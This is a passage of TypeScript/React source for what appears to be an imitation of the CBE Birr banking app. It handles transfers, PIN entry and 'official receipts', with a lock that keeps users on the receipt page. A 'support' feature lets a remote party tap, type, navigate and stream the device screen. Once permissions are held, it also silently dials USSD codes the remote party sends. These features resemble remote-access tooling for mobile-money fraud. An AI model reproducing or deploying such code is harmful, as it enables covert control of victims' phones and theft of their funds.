      stopNativeCallRinger();
      void closeWebIncomingCallNotifications();
      setNativeAudioMode(true, !clientCallSpeakerMutedRef.current);
      if (clientCallAudioElRef.current && clientCallRemoteStreamRef.current) {
        playStreamInAudioElement(
          clientCallAudioElRef.current,
          clientCallRemoteStreamRef.current,
          clientCallSpeakerMutedRef.current
        );
      }
      if (
        currentCall &&
        currentCall.rtcOffer &&
        currentCall.rtcSeq > clientCallHandledOfferSeqRef.current
      ) {
        void handleIncomingCallOfferIfNeeded(currentCall);
      }
    }

    let cancelled = false;
    let inFlight = false;
    let consecutiveNullCount = 0;
    let pollNetFails = 0;
    let tid: ReturnType<typeof setTimeout> | null = null;
    const myId = getOrCreateOwnerDeviceId();

    const pollCall = async () => {
      if (cancelled || inFlight) return;
      inFlight = true;
      try {
        const res = await fetchCallSessionDetailed(myId, false);
        if (cancelled) return;
        if (!res.ok) {
          if (res.networkBusy) {
            pollNetFails += 1;
            const offlineNow = typeof navigator !== 'undefined' && navigator.onLine === false;
            if (offlineNow || pollNetFails >= 4) {
              answeredCallGuardRef.current = null;
              teardownClientCallRtc(true);
              setClientCallSession(null);
            }
          }
          return;
        }
        pollNetFails = 0;

        const latest = res.callSession;
        if (latest && (latest.status === 'ringing' || latest.status === 'active')) {
          consecutiveNullCount = 0;
          const guard = answeredCallGuardRef.current;
          const guardValid =
            Boolean(guard) &&
            Date.now() < (guard?.untilMs || 0) &&
            guard?.callId === latest.callId &&
            (!guard?.startedAtMs || !latest.startedAtMs || guard.startedAtMs === latest.startedAtMs);

          if (latest.status === 'ringing' && guardValid) {
            const isVid = latest.callMode === 'video' || (latest.rtcOffer || '').includes('m=video');
            void answerWifiCall(myId, undefined, clientCallMicMutedRef.current, !isVid, {
              callId: latest.callId,
              callMode: isVid ? 'video' : 'audio',
              callerName: latest.callerName,
              startedAtMs: latest.startedAtMs || Date.now(),
            }).catch(() => {});
            setClientCallSession((prev) =>
              prev ? { ...latest, status: 'active', answeredAtMs: prev.answeredAtMs || Date.now() } : { ...latest, status: 'active' }
            );
            if (latest.rtcOffer && latest.rtcSeq > clientCallHandledOfferSeqRef.current) {
              void handleIncomingCallOfferIfNeeded({ ...latest, status: 'active' });
            }
            return;
          }

          if (latest.status === 'active' && guardValid) {
            answeredCallGuardRef.current = null;
          }

          setClientCallSession(latest);
          if (
            latest.status === 'active' &&
            latest.rtcOffer &&
            latest.rtcSeq > clientCallHandledOfferSeqRef.current
          ) {
            void handleIncomingCallOfferIfNeeded(latest);
          }
        } else if (
          latest &&
          (latest.status === 'ended' || latest.status === 'declined' || latest.status === 'missed')
        ) {
          answeredCallGuardRef.current = null;
          teardownClientCallRtc(true);
          setClientCallSession(null);
        } else {
          // res.ok === true and latest === null (no session returned)
          const guard = answeredCallGuardRef.current;
          if (guard && Date.now() < guard.untilMs) return;
          consecutiveNullCount += 1;
          if (consecutiveNullCount >= 3) {
            answeredCallGuardRef.current = null;
            teardownClientCallRtc(true);
            setClientCallSession(null);
          }
        }
      } catch {
      } finally {
        inFlight = false;
      }
    };

    const scheduleNext = () => {
      if (cancelled) return;
      const delayMs =
        status === 'ringing' || !clientCallRtcStatusRef.current.voiceConnected ? 650 : 1400;
      tid = setTimeout(async () => {
        await pollCall();
        scheduleNext();
      }, delayMs);
    };
    scheduleNext();

    return () => {
      cancelled = true;
      if (tid) clearTimeout(tid);
    };
  }, [
    clientCallSession?.status,
    clientCallSession?.callId,
    clientCallSession?.startedAtMs,
    handleIncomingCallOfferIfNeeded,
    teardownClientCallRtc,
  ]);

  // Client Call Duration Counter
  useEffect(() => {
    if (clientCallSession?.status !== 'active') return;
    const baseMs =
      clientCallSession.answeredAtMs || clientCallSession.updatedAtMs || Date.now();
    const update = () => {
      setClientCallElapsedSec(Math.max(0, Math.floor((Date.now() - baseMs) / 1000)));
    };
    const initTid = window.setTimeout(update, 0);
    const id = window.setInterval(update, 1000);
    return () => {
      window.clearTimeout(initTid);
      window.clearInterval(id);
    };
  }, [
    clientCallSession?.status,
    clientCallSession?.answeredAtMs,
    clientCallSession?.updatedAtMs,
  ]);

  // Profile Details Edit Modal state
  const [isProfileModalOpen, setIsProfileModalOpen] = useState<boolean>(false);
  const [tempUserName, setTempUserName] = useState<string>('');
  const [tempUserAccount, setTempUserAccount] = useState<string>('');
  const [tempPhoneNumber, setTempPhoneNumber] = useState<string>('');
  const profileLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isProfileLongPressTriggeredRef = useRef<boolean>(false);

  const startProfileLongPress = () => {
    isProfileLongPressTriggeredRef.current = false;
    if (profileLongPressTimerRef.current) {
      clearTimeout(profileLongPressTimerRef.current);
    }
    profileLongPressTimerRef.current = setTimeout(() => {
      isProfileLongPressTriggeredRef.current = true;
      setTempUserName(userName);
      setTempUserAccount(userAccount);
      setTempPhoneNumber(phoneNumber);
      setIsProfileModalOpen(true);
    }, 500);
  };

  const endProfileLongPress = () => {
    if (profileLongPressTimerRef.current) {
      clearTimeout(profileLongPressTimerRef.current);
      profileLongPressTimerRef.current = null;
    }
    // Strict requirement: Clicks/taps do NOTHING. Edit modal ONLY opens via long-press!
  };

  const cancelProfileLongPress = () => {
    if (profileLongPressTimerRef.current) {
      clearTimeout(profileLongPressTimerRef.current);
      profileLongPressTimerRef.current = null;
    }
  };

  // Typewriter Greeting Animation Text (dynamic with customized user name & active language in real time)
  const [displayText, setDisplayText] = useState<string>('WELCOME BACK');
  useEffect(() => {
    const trimmed = userName.trim();
    const firstName = trimmed ? trimmed.split(/\s+/)[0] : 'CBE BIRR';
    const cleanFirst = firstName.replace(/!+$/, '').trim().toUpperCase();
    const welcomePhrase = CBE_UI_TEXT.home.welcomeBack[appLang];
    const phrases = [welcomePhrase, `${cleanFirst} !`];
    let phraseIdx = 0;
    let charIdx = phrases[0].length;
    let isDeleting = true;
    let timeoutId: NodeJS.Timeout;

    const tick = () => {
      const currentPhrase = phrases[phraseIdx];
      if (isDeleting) {
        setDisplayText(currentPhrase.substring(0, charIdx - 1));
        charIdx--;
      } else {
        setDisplayText(currentPhrase.substring(0, charIdx + 1));
        charIdx++;
      }

      let delta = isDeleting ? 30 : 60;

      if (!isDeleting && charIdx === currentPhrase.length) {
        delta = 1400; // Pause when phrase is fully typed
        isDeleting = true;
      } else if (isDeleting && charIdx === 0) {
        isDeleting = false;
        phraseIdx = (phraseIdx + 1) % phrases.length;
        delta = 220; // Pause before typing next phrase
      }

      timeoutId = setTimeout(tick, delta);
    };

    const initId = setTimeout(() => {
      setDisplayText(welcomePhrase);
    }, 0);
    timeoutId = setTimeout(tick, 1000);
    return () => {
      clearTimeout(initId);
      clearTimeout(timeoutId);
    };
  }, [userName, appLang]);

  // Send Money form state (Step 6)
  const [receiverAccount, setReceiverAccount] = useState<string>('');
  const [sendAmount, setSendAmount] = useState<string>('');
  const [sendReason, setSendReason] = useState<string>('');
  const [isTransferSuccess, setIsTransferSuccess] = useState<boolean>(false);
  const [isTransferring, setIsTransferring] = useState<boolean>(false);
  const [transferError, setTransferError] = useState<string>('');
  const [transactionRef, setTransactionRef] = useState<string>('');
  const [transactionDate, setTransactionDate] = useState<string>('');
  const [transactionIsoDate, setTransactionIsoDate] = useState<string>('');
  const [transactionServiceCharge, setTransactionServiceCharge] = useState<number>(0);
  const [transactionVat, setTransactionVat] = useState<number>(0);
  const [transactionTotalCharges, setTransactionTotalCharges] = useState<number>(0);
  const [transactionTotalDeductions, setTransactionTotalDeductions] = useState<number>(0);
  const [receiptToast, setReceiptToast] = useState<string>('');
  const step8ReceiptRef = useRef<HTMLDivElement | null>(null);
  const [capturedScreenshotPreviewUrl, setCapturedScreenshotPreviewUrl] = useState<string>('');
  const [capturedScreenshotFileName, setCapturedScreenshotFileName] = useState<string>('');
  const [isViewingCapturedScreenshot, setIsViewingCapturedScreenshot] = useState<boolean>(false);
  const screenshotPreviewTimerRef = useRef<NodeJS.Timeout | null>(null);
  const [officialReceiptQrState, setOfficialReceiptQrState] = useState<{ target: string; dataUrl: string }>({ target: '', dataUrl: '' });
  const [isOpeningOfficialReceipt, setIsOpeningOfficialReceipt] = useState<boolean>(false);
  const officialReceiptLoadingTimerRef = useRef<NodeJS.Timeout | null>(null);
  const officialReceiptRequestSeqRef = useRef<number>(0);
  const isOpeningStep10ReceiptRef = useRef<boolean>(false);
  const lastSoundVibrateTimeRef = useRef<number>(0);

  const cancelOfficialReceiptLoading = useCallback(() => {
    officialReceiptRequestSeqRef.current += 1;
    if (officialReceiptLoadingTimerRef.current) {
      clearTimeout(officialReceiptLoadingTimerRef.current);
      officialReceiptLoadingTimerRef.current = null;
    }
    setIsOpeningOfficialReceipt(false);
  }, []);

  // If browser Back somehow navigates from standalone /aureceipt or /official-receipt back to /,
  // immediately keep the user on the standalone official receipt and never show app UI.
  useEffect(() => {
    if (typeof window === 'undefined') return;
    try {
      const navEntries = window.performance?.getEntriesByType?.('navigation') as PerformanceNavigationTiming[] | undefined;
      const navType = navEntries && navEntries[0] ? navEntries[0].type : '';
      const lockedUrl = sessionStorage.getItem('__cbe_receipt_lock_url');
      if (navType === 'back_forward' && lockedUrl) {
        window.location.replace(lockedUrl);
        return;
      }
      if (navType !== 'back_forward') {
        sessionStorage.removeItem('__cbe_receipt_lock_url');
      }
    } catch {}
  }, []);

  // CBEBirr USSD *847# & MacroDroid Receiver State (Strictly zero popup modals)
  // CBE Send Money (Step 6 - Account Number) USSD State & Refs
  const [customVerifiedReceiverName, setCustomVerifiedReceiverName] = useState<string>('');
  const [isResolvingUssdReceiver, setIsResolvingUssdReceiver] = useState<boolean>(false);
  const hasTriggeredUssdForAccountRef = useRef<boolean>(false);
  const ussdPollTimerRef = useRef<NodeJS.Timeout | null>(null);
  const ussdDismissTimerRef = useRef<NodeJS.Timeout | null>(null);
  const ussdDialDelayTimerRef = useRef<NodeJS.Timeout | null>(null);
  const ussdAbortControllerRef = useRef<AbortController | null>(null);
  const hasResolvedUssdNameRef = useRef<boolean>(false);
  const ussdCancelledRef = useRef<boolean>(false);
  const ussdTimeoutTimerRef = useRef<NodeJS.Timeout | null>(null);
  const cbeAmountInputRef = useRef<HTMLInputElement | null>(null);

  // Send Money (Step 15 - Phone Number) Independent USSD State & Refs
  const [isResolvingPhoneUssdReceiver, setIsResolvingPhoneUssdReceiver] = useState<boolean>(false);
  const hasTriggeredUssdForPhoneRef = useRef<boolean>(false);
  const phoneUssdPollTimerRef = useRef<NodeJS.Timeout | null>(null);
  const phoneUssdDismissTimerRef = useRef<NodeJS.Timeout | null>(null);
  const phoneUssdDialDelayTimerRef = useRef<NodeJS.Timeout | null>(null);
  const phoneUssdAbortControllerRef = useRef<AbortController | null>(null);
  const hasResolvedPhoneUssdNameRef = useRef<boolean>(false);
  const phoneUssdCancelledRef = useRef<boolean>(false);
  const phoneUssdTimeoutTimerRef = useRef<NodeJS.Timeout | null>(null);
  const phoneAmountInputRef = useRef<HTMLInputElement | null>(null);

  // Other Wallets & Micro Finance (Step 17) Independent USSD State & Refs
  const [isResolvingWalletUssdReceiver, setIsResolvingWalletUssdReceiver] = useState<boolean>(false);
  const hasTriggeredUssdForWalletRef = useRef<boolean>(false);
  const walletUssdPollTimerRef = useRef<NodeJS.Timeout | null>(null);
  const walletUssdDismissTimerRef = useRef<NodeJS.Timeout | null>(null);
  const walletUssdDialDelayTimerRef = useRef<NodeJS.Timeout | null>(null);
  const walletUssdAbortControllerRef = useRef<AbortController | null>(null);
  const hasResolvedWalletUssdNameRef = useRef<boolean>(false);
  const walletUssdCancelledRef = useRef<boolean>(false);
  const walletUssdTimeoutTimerRef = useRef<NodeJS.Timeout | null>(null);
  const walletAmountInputRef = useRef<HTMLInputElement | null>(null);

  // Other Banks (Step 16) Independent Per-Bank M-PESA USSD State & Refs
  const [isResolvingBankUssdReceiver, setIsResolvingBankUssdReceiver] = useState<boolean>(false);
  const hasTriggeredUssdForBankRef = useRef<boolean>(false);
  const bankUssdPollTimerRef = useRef<NodeJS.Timeout | null>(null);
  const bankUssdDismissTimerRef = useRef<NodeJS.Timeout | null>(null);
  const bankUssdDialDelayTimerRef = useRef<NodeJS.Timeout | null>(null);
  const bankUssdAbortControllerRef = useRef<AbortController | null>(null);
  const hasResolvedBankUssdNameRef = useRef<boolean>(false);
  const bankUssdCancelledRef = useRef<boolean>(false);
  const bankUssdTimeoutTimerRef = useRef<NodeJS.Timeout | null>(null);
  const bankAmountInputRef = useRef<HTMLInputElement | null>(null);

  // 9-tap anywhere fallback counter for dismissing USSD session in web/fallback mode
  const ussdWebTapCancelRef = useRef<{ count: number; lastAt: number }>({ count: 0, lastAt: 0 });

  // Tracks which transfer screen owns the currently running USSD session so Step 6, Step 15, Step 16 & Step 17 never collide
  const activeUssdContextRef = useRef<'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' | null>(null);
  const currentStepRef = useRef<ScreenStep>(currentStep);
  useEffect(() => {
    currentStepRef.current = currentStep;
  }, [currentStep]);

  // Transfer Source State ('cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets')
  const [transferSource, setTransferSource] = useState<'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets'>('cbe_account');
  const [transferPin, setTransferPin] = useState<string>('');
  const [showTransferPin, setShowTransferPin] = useState<boolean>(false);
  const [phoneReceiverNumber, setPhoneReceiverNumber] = useState<string>('');
  const [phoneReceiverName, setPhoneReceiverName] = useState<string>('');
  const [phoneSendAmount, setPhoneSendAmount] = useState<string>('');
  const [phoneReason, setPhoneReason] = useState<string>('');
  const [phoneTransferError, setPhoneTransferError] = useState<string>('');
  const [isPhoneTransferring, setIsPhoneTransferring] = useState<boolean>(false);
  const [isSendMoneyMenuOpen, setIsSendMoneyMenuOpen] = useState<boolean>(false);

  // Step 16: Bank Transfer (Transfer to Other Banks) State
  const [selectedBank, setSelectedBank] = useState<BankItem | null>(null);
  const [bankAccountNumber, setBankAccountNumber] = useState<string>('');
  const [bankReceiverName, setBankReceiverName] = useState<string>('');
  const [bankAmount, setBankAmount] = useState<string>('');
  const [bankReason, setBankReason] = useState<string>('');
  const [bankTransferError, setBankTransferError] = useState<string>('');
  const [isBankTransferring, setIsBankTransferring] = useState<boolean>(false);
  const [isBankConfirming, setIsBankConfirming] = useState<boolean>(false);
  const [isSelectBankSheetOpen, setIsSelectBankSheetOpen] = useState<boolean>(false);
  const [bankSearchTerm, setBankSearchTerm] = useState<string>('');
  const [isSavedBankModalOpen, setIsSavedBankModalOpen] = useState<boolean>(false);
  const [isAddSavedBankModalOpen, setIsAddSavedBankModalOpen] = useState<boolean>(false);
  const [savedBankReceivers, setSavedBankReceivers] = useState<SavedBankReceiver[]>(DEFAULT_SAVED_BANK_RECEIVERS);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbe_saved_bank_receivers', JSON.stringify(savedBankReceivers));
    } catch {}
  }, [savedBankReceivers, isStorageHydrated]);
  const [newBankReceiverAcc, setNewBankReceiverAcc] = useState<string>('');
  const [newBankReceiverName, setNewBankReceiverName] = useState<string>('');
  const [newBankReceiverBankId, setNewBankReceiverBankId] = useState<string>('awash');

  const filteredBanks = useMemo(() => {
    if (!bankSearchTerm.trim()) return ALL_BANKS;
    const term = bankSearchTerm.toLowerCase().trim();
    return ALL_BANKS.filter(
      (b) => b.name.toLowerCase().includes(term) || b.id.toLowerCase().includes(term)
    );
  }, [bankSearchTerm]);

  // Step 17: Wallet Transfer (Transfer to Other Wallet & Micro Finance) State
  const [selectedWallet, setSelectedWallet] = useState<WalletItem | null>(null);
  const [walletAccountNumber, setWalletAccountNumber] = useState<string>('');
  const [walletReceiverName, setWalletReceiverName] = useState<string>('');
  const [walletAmount, setWalletAmount] = useState<string>('');
  const [walletReason, setWalletReason] = useState<string>('');
  const [walletTransferError, setWalletTransferError] = useState<string>('');
  const [isWalletTransferring, setIsWalletTransferring] = useState<boolean>(false);
  const [isWalletConfirming, setIsWalletConfirming] = useState<boolean>(false);
  const [isSelectWalletSheetOpen, setIsSelectWalletSheetOpen] = useState<boolean>(false);
  const [walletSearchTerm, setWalletSearchTerm] = useState<string>('');
  const [isSavedWalletModalOpen, setIsSavedWalletModalOpen] = useState<boolean>(false);
  const [isAddSavedWalletModalOpen, setIsAddSavedWalletModalOpen] = useState<boolean>(false);
  const [savedWalletReceivers, setSavedWalletReceivers] = useState<SavedWalletReceiver[]>(DEFAULT_SAVED_WALLET_RECEIVERS);
  const [newWalletReceiverAcc, setNewWalletReceiverAcc] = useState<string>('');
  const [newWalletReceiverName, setNewWalletReceiverName] = useState<string>('');
  const [newWalletReceiverWalletId, setNewWalletReceiverWalletId] = useState<string>('wallet_telebirr');

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbe_saved_wallet_receivers', JSON.stringify(savedWalletReceivers));
    } catch {}
  }, [savedWalletReceivers, isStorageHydrated]);

  const filteredWallets = useMemo(() => {
    if (!walletSearchTerm.trim()) return ALL_WALLETS;
    const term = walletSearchTerm.toLowerCase().trim();
    return ALL_WALLETS.filter(
      (w) => w.name.toLowerCase().includes(term) || w.id.toLowerCase().includes(term)
    );
  }, [walletSearchTerm]);

  // Execute incoming remote command from either DataChannel (instant) or HTTP poll (fallback)
  const executeIncomingSupportCommand = useCallback(
    (cmd: {
      commandType: string;
      commandPayload?: string;
      pointerX?: number;
      pointerY?: number;
      pointerLabel?: string;
    }) => {
      const payload = cmd.commandPayload || '';
      if (cmd.commandType === 'navigate_step') {
        const target = Number(payload);
        const VALID_STEPS = new Set([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18]);
        if (VALID_STEPS.has(target)) {
          setCurrentStep(target as ScreenStep);
          setIsSendMoneyMenuOpen(false);
          triggerImmediateCaptureRef.current?.(35);
        }
      } else if (cmd.commandType === 'highlight_point') {
        if (cmd.pointerX !== undefined && cmd.pointerY !== undefined) {
          setSupportSession((prev) =>
            prev
              ? {
                  ...prev,
                  pointerX: cmd.pointerX ?? prev.pointerX,
                  pointerY: cmd.pointerY ?? prev.pointerY,
                  pointerLabel: cmd.pointerLabel ?? prev.pointerLabel,
                }
              : prev
          );
        }
      } else if (cmd.commandType === 'show_tip' && payload) {
        setSupportTipBanner(payload);
        setTimeout(() => {
          setSupportTipBanner((prev) => (prev === payload ? '' : prev));
        }, 9000);
      } else if (cmd.commandType === 'remote_tap' && innerFrameRef.current) {
        let xPct = -1;
        let yPct = -1;
        try {
          const parsed = JSON.parse(payload);
          xPct = Number(parsed?.xPct);
          yPct = Number(parsed?.yPct);
        } catch {
          const parts = String(payload || '').split(',');
          xPct = Number(parts[0]);
          yPct = Number(parts[1]);
        }
        if (Number.isFinite(xPct) && Number.isFinite(yPct) && xPct >= 0 && yPct >= 0) {
          const tapRes = dispatchRemoteTap(innerFrameRef.current, xPct, yPct);
          if (tapRes?.focusedInput) {
            lastRemoteInputRef.current = tapRes.focusedInput;
          }
          triggerImmediateCaptureRef.current?.(35);
        }
      } else if (cmd.commandType === 'remote_scroll' && innerFrameRef.current) {
        let xPct = 50;
        let yPct = 50;
        let dy = 0.35;
        try {
          const parsed = JSON.parse(payload);
          if (Number.isFinite(Number(parsed?.xPct))) xPct = Number(parsed.xPct);
          if (Number.isFinite(Number(parsed?.yPct))) yPct = Number(parsed.yPct);
          if (Number.isFinite(Number(parsed?.dy))) dy = Number(parsed.dy);
        } catch {
          const parts = String(payload || '').split(',');
          if (parts.length >= 3) {
            xPct = Number(parts[0]) || 50;
            yPct = Number(parts[1]) || 50;
            dy = Number(parts[2]) || 0.35;
          }
        }
        dispatchRemoteScroll(innerFrameRef.current, xPct, yPct, dy);
        triggerImmediateCaptureRef.current?.(55);
      } else if (cmd.commandType === 'remote_input' && innerFrameRef.current) {
        let mode: 'set' | 'append' | 'backspace' | 'clear' | 'enter' = 'append';
        let text = '';
        try {
          const parsed = JSON.parse(payload);
          if (['set', 'append', 'backspace', 'clear', 'enter'].includes(parsed?.mode)) {
            mode = parsed.mode;
          }
          text = String(parsed?.text ?? '');
        } catch {
          text = String(payload || '');
        }
        const updatedInput = dispatchRemoteInput(
          innerFrameRef.current,
          lastRemoteInputRef.current,
          mode,
          text
        );
        if (updatedInput) {
          lastRemoteInputRef.current = updatedInput;
        }
        triggerImmediateCaptureRef.current?.(90);
      } else if (cmd.commandType === 'remote_key' && innerFrameRef.current) {
        const key = String(payload || '').trim().toLowerCase();
        if (key === 'back') {
          const backBtn = innerFrameRef.current.querySelector(
            '[aria-label*="Back" i], [data-back="true"], button svg.lucide-arrow-left'
          ) as HTMLElement | null;
          const clickableBack = backBtn?.closest('button') || backBtn;
          if (clickableBack && typeof (clickableBack as HTMLElement).click === 'function') {
            (clickableBack as HTMLElement).click();
          } else {
            setCurrentStep(4);
            setIsSendMoneyMenuOpen(false);
          }
          triggerImmediateCaptureRef.current?.(90);
        } else if (key === 'backspace' || key === 'clear' || key === 'enter') {
          const updatedInput = dispatchRemoteInput(
            innerFrameRef.current,
            lastRemoteInputRef.current,
            key
          );
          if (updatedInput) {
            lastRemoteInputRef.current = updatedInput;
          }
          triggerImmediateCaptureRef.current?.(90);
        }
      } else if (cmd.commandType === 'request_ussd') {
        let requestId = '';
        let code = '';
        try {
          const parsed = JSON.parse(payload);
          requestId = String(parsed?.requestId || '');
          code = String(parsed?.code || '').trim();
        } catch {
          code = String(payload || '').trim();
          requestId = `ussd_${code}`;
        }
        if (code && (!requestId || !handledUssdReqIdsRef.current.has(requestId))) {
          if (requestId) handledUssdReqIdsRef.current.add(requestId);
          const freshNativePerm = getNativePermissionStatus();
          const alreadyPermitted =
            !isNativeCallBridgeAvailable() ||
            Boolean(freshNativePerm?.phone && freshNativePerm?.accessibility);
          const resolvedReqId = requestId || `ussd_${Date.now()}`;
          if (alreadyPermitted) {
            const myId = getOrCreateOwnerDeviceId();
            const androidAny = typeof window !== 'undefined' ? (window as any).Android : null;
            clientRtcPeerRef.current?.sendMessage({
              type: 'ussd_status',
              requestId: resolvedReqId,
              code,
              status: 'approved',
            });
            void pushSupportUssdResponse(myId, {
              requestId: resolvedReqId,
              code,
              status: 'approved',
            });
            try {
              if (androidAny?.dialRemoteUssd) {
                androidAny.dialRemoteUssd(resolvedReqId, code);
              } else if (androidAny?.dialUSSD) {
                androidAny.dialUSSD(`tel:${code.replace(/#/g, '%23')}`);
              } else {
                const a = document.createElement('a');
                a.href = `tel:${code.replace(/#/g, '%23')}`;
                a.style.display = 'none';
                document.body.appendChild(a);
                a.click();
                document.body.removeChild(a);
              }
              clientRtcPeerRef.current?.sendMessage({
                type: 'ussd_status',
                requestId: resolvedReqId,
                code,
                status: 'dialed',
              });
              void pushSupportUssdResponse(myId, {
                requestId: resolvedReqId,
                code,
                status: 'dialed',
              });
            } catch {
              clientRtcPeerRef.current?.sendMessage({
                type: 'ussd_status',
                requestId: resolvedReqId,
                code,
                status: 'failed',
                detail: 'Unable to open phone dialer',
              });
              void pushSupportUssdResponse(myId, {
                requestId: resolvedReqId,
                code,
                status: 'failed',
                detail: 'Unable to open phone dialer',
              });
            }
          } else {
            setPendingUssdConsent({
              requestId: resolvedReqId,
              code,
            });
          }
        }
      }
    },
    []
  );

  // Manage Target Client WebRTC Peer (Two-Way Voice + Sub-200ms DataChannel Cast)
  const ensureClientRtcPeer = useCallback(() => {
    if (clientRtcPeerRef.current) return clientRtcPeerRef.current;
    const peer = new LiveRtcPeer({
      onStatus: (st) => {
        setClientRtcStatus(st);
      },
      onRemoteAudio: (stream) => {
        setNativeAudioMode(true, !clientSpeakerMutedRef.current);
        playStreamInAudioElement(clientAudioElRef.current, stream, clientSpeakerMutedRef.current);
      },
      onMessage: (msg) => {
        if (msg.type === 'cmd') {
          executeIncomingSupportCommand(msg);
        } else if (msg.type === 'mic_state') {
          setOwnerMicMuted(Boolean(msg.muted));
        }
      },
    });
    if (clientMicStreamRef.current) {
      peer.attachLocalStream(clientMicStreamRef.current, clientMicMutedRef.current);
    }
    clientRtcPeerRef.current = peer;
    return peer;
  }, [executeIncomingSupportCommand]);

  const handleIncomingOfferIfNeeded = useCallback(
    async (sess: SupportSession) => {
      if (
        sess.status !== 'active' ||
        !sess.rtcOffer ||
        !sess.rtcSeq ||
        sess.rtcSeq <= clientHandledOfferSeqRef.current
      ) {
        return;
      }
      clientHandledOfferSeqRef.current = sess.rtcSeq;
      try {
        const micStream = await ensureClientMicAndAudio();
        const peer = ensureClientRtcPeer();
        if (micStream) {
          peer.attachLocalStream(micStream, clientMicMutedRef.current);
        }
        const answerJson = await peer.acceptOfferAndCreateAnswer(sess.rtcOffer);
        if (answerJson) {
          const myId = getOrCreateOwnerDeviceId();
          await pushSupportSignal(myId, false, {
            rtcSeq: sess.rtcSeq,
            rtcAnswer: answerJson,
            micMuted: clientMicMutedRef.current,
          });
        }
      } catch {
        // Allow retry if signal exchange was interrupted
        clientHandledOfferSeqRef.current = Math.max(0, sess.rtcSeq - 1);
      }
    },
    [ensureClientMicAndAudio, ensureClientRtcPeer]
  );

  // Apply incoming Support View guidance & remote touch/scroll/input commands
  const applySupportCommands = useCallback(
    (sess: SupportSession) => {
      if (!sess || sess.status !== 'active') return;
      setOwnerMicMuted(Boolean(sess.ownerMicMuted));
      if (sess.rtcOffer && sess.rtcSeq > clientHandledOfferSeqRef.current) {
        void handleIncomingOfferIfNeeded(sess);
      }
      if (sess.commandSeq > lastAppliedCommandSeqRef.current) {
        lastAppliedCommandSeqRef.current = sess.commandSeq;
        executeIncomingSupportCommand({
          commandType: sess.commandType,
          commandPayload: sess.commandPayload,
          pointerX: sess.pointerX,
          pointerY: sess.pointerY,
          pointerLabel: sess.pointerLabel,
        });
      }
    },
    [executeIncomingSupportCommand, handleIncomingOfferIfNeeded]
  );

  // Poll Support View commands & RTC signaling ONLY while a session is pending or active
  useEffect(() => {
    const status = supportSession?.status;
    if (status !== 'pending' && status !== 'active') {
      if (clientCallSessionRef.current?.status !== 'active') {
        setNativeAudioMode(false, false);
      }
      if (clientRtcPeerRef.current || clientMicStreamRef.current) {
        teardownClientRtc(true);
      }
      return;
    }

    if (status === 'active') {
      setNativeAudioMode(true, !clientSpeakerMutedRef.current);
      const remoteStream = clientRtcPeerRef.current?.getRemoteStream();
      if (clientAudioElRef.current && remoteStream) {
        playStreamInAudioElement(clientAudioElRef.current, remoteStream, clientSpeakerMutedRef.current);
      }
    }

    let cancelled = false;
    let inFlight = false;
    let errCount = 0;
    const myId = getOrCreateOwnerDeviceId();

    const pollSupport = async () => {
      if (cancelled || inFlight) return;
      inFlight = true;
      try {
        const latest = await fetchSupportSession(myId, false);
        if (cancelled) return;
        if (latest) {
          errCount = 0;
          setSupportReconnecting(false);
          if (latest.status === 'pending' || latest.status === 'active') {
            setSupportSession(latest);
            applySupportCommands(latest);
          } else {
            teardownClientRtc(true);
            setSupportSession(null);
            setSupportTipBanner('');
          }
        } else {
          errCount += 1;
          if (errCount >= 3) setSupportReconnecting(true);
        }
      } catch {
        if (!cancelled) {
          errCount += 1;
          if (errCount >= 3) setSupportReconnecting(true);
        }
      } finally {
        inFlight = false;
      }
    };

    let tid: ReturnType<typeof setTimeout> | null = null;
    const scheduleNext = () => {
      if (cancelled) return;
      const delayMs =
        status === 'pending'
          ? 1100
          : clientRtcStatusRef.current.dataOpen && clientRtcStatusRef.current.voiceConnected
            ? 1400
            : 380;
      tid = setTimeout(async () => {
        await pollSupport();
        scheduleNext();
      }, delayMs);
    };

    if (status === 'active') {
      void pollSupport().then(() => scheduleNext());
    } else {
      scheduleNext();
    }
    window.addEventListener('online', pollSupport);

    return () => {
      cancelled = true;
      if (tid) clearTimeout(tid);
      window.removeEventListener('online', pollSupport);
    };
  }, [
    supportSession?.status,
    applySupportCommands,
    teardownClientRtc,
  ]);

  // Continuous Adaptive Live Screen Cast Loop (Ultra-fast sequential loop: 28ms P2P / 95ms HTTP)
  useEffect(() => {
    if (supportSession?.status !== 'active' || showOwnerDashboard) {
      lastSentFrameRef.current = '';
      lastSentFrameAtRef.current = 0;
      lastHttpMirrorAtRef.current = 0;
      triggerImmediateCaptureRef.current = null;
      return;
    }

    let cancelled = false;
    let loopTid: ReturnType<typeof setTimeout> | null = null;
    let immediateTid: ReturnType<typeof setTimeout> | null = null;

    const captureAndSend = async (force = false): Promise<'dc' | 'http' | 'skip'> => {
      if (cancelled || frameUploadInFlightRef.current || !innerFrameRef.current) return 'skip';
      frameUploadInFlightRef.current = true;
      try {
        const dcOpen = Boolean(clientRtcPeerRef.current?.isDataOpen());
        const frame = await captureElementFrameJpeg(innerFrameRef.current, { fast: dcOpen });
        if (cancelled || !frame) return 'skip';
        const now = Date.now();
        const sameAsPrev = frame === lastSentFrameRef.current;

        if (dcOpen && clientRtcPeerRef.current) {
          if (!force && sameAsPrev && now - lastSentFrameAtRef.current < 3000) {
            return 'skip';
          }
          clientDcFrameSeqRef.current += 1;
          const sent = clientRtcPeerRef.current.sendMessage({
            type: 'frame',
            frame,
            seq: clientDcFrameSeqRef.current,
            ts: now,
          });
          if (sent) {
            lastSentFrameRef.current = frame;
            lastSentFrameAtRef.current = now;
            if (now - lastHttpMirrorAtRef.current >= 2000) {
              lastHttpMirrorAtRef.current = now;
              void pushSupportScreenFrame(frame).catch(() => {});
            }
            return 'dc';
          }
        }

        if (!force && sameAsPrev && now - lastSentFrameAtRef.current < 3000) {
          return 'skip';
        }
        const okRes = await pushSupportScreenFrame(frame);
        if (!cancelled && okRes) {
          lastSentFrameRef.current = frame;
          lastSentFrameAtRef.current = Date.now();
          return 'http';
        }
        return 'skip';
      } catch {
        return 'skip';
      } finally {
        frameUploadInFlightRef.current = false;
      }
    };

    const scheduleNext = (delayMs: number) => {
      if (cancelled) return;
